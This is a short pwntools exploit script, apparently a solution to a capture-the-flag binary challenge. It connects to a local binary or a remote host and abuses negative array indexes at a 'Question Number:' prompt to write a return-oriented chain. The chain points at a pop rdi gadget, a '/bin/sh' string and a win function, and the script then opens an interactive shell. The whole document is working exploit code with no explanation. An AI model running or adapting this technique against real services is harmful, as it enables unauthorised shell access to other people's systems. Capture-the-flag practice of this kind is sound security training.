from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./pwn"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return exe.process()

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def aw(idx, data):
    sla(b'Question Number:', str(idx).encode())
    sla(b'Result:', str(data))

def main():
    pop_rdi = 0x4012f1
    win = 0x4012E0
    payload = [pop_rdi, next(exe.search(b'/bin/sh\x00')), win]
    aw(-1, win)
    aw(-2, next(exe.search(b'/bin/sh\x00')))
    aw(-3, pop_rdi)
    check()

if __name__ == "__main__":
    main()
